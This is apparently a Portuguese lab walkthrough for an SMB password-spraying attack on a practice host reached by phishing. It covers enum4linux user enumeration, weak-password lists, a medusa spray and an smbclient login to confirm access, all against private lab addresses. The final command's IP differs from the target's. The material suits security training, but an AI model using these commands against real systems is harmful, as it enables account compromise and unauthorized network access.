Serviço smb - protocolo rede Microsoft utilizado para compartilhar arquivos na rede interna 

censario hipotético onde voce conseguiu acesso a uma rede interna por phishing e descobriu um servidor smb ativo, o nosso proximo passo após descobrir o smb ativos, é descobrir as contas existentes no sistema e testar senhas fracas, discretamente sem bloquear nenhuma conta 

password sprayng - usar uma senha comum para muitos usuários 



Primeira etapa: enumeração de usuários com enumforlinux

enum4linux -a 192.168.56.104 | tee enum4_output.txt

(Esse comando irá enumerar os usuarios e salvar no arquivo enum4_output.txt

<img width="641" height="204" alt="image" src="https://github.com/user-attachments/assets/740a4565-ec9e-42cf-bd1a-71ffb67636c6" />

less enum4_output.txt

(abrir o comando que acabamos de rodar)

users localizados com esse script

<img width="744" height="571" alt="image" src="https://github.com/user-attachments/assets/0a4793c9-f961-487a-98d8-c5dda82f8b77" />

próxima etapa criar uma wordlst de usuários 

$ echo -e "user\nmsfadmin\nservice" > smb_users.txt

o arquivo criado smb.user irá alimentar a nossa ferramenta de ataque

E para criar a senhas iremos utilizar o seguinte script:

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt


<img width="679" height="151" alt="image" src="https://github.com/user-attachments/assets/2aef13ce-6f0e-46ab-a799-fc03c899e751" />

Agora iremos realizar o ataque utilizando o script = 

medusa -h 192.168.56.104 -U smb_users.txt -P senhas_spray.txt -M smbnt -t
2 -T 50

(Tenta autenticar (password-spray/brute-force) no serviço SMB do host 192.168.56.104 usando listas de usuários (smb_users.txt) e senhas (senhas_spray.txt), com paralelismo controlado.)

<img width="642" height="119" alt="image" src="https://github.com/user-attachments/assets/655b7573-dcd0-4597-970d-937253be4055" />

Se o ataque funcionar irá identificar os logins no retorno ACCOUNT FOUND:

<img width="641" height="239" alt="image" src="https://github.com/user-attachments/assets/80f07d1a-3137-4b24-a557-8152dd81d166" />

Para conectar ao Smb e comprovar que o ataque funcionou, utilize o script: 


smbclient -L //192.168.56.102 -U msfadmin

E após isso digite a senha. 

<img width="758" height="391" alt="image" src="https://github.com/user-attachments/assets/adfcfa13-ca09-40f2-b906-01b9d379f45d" />

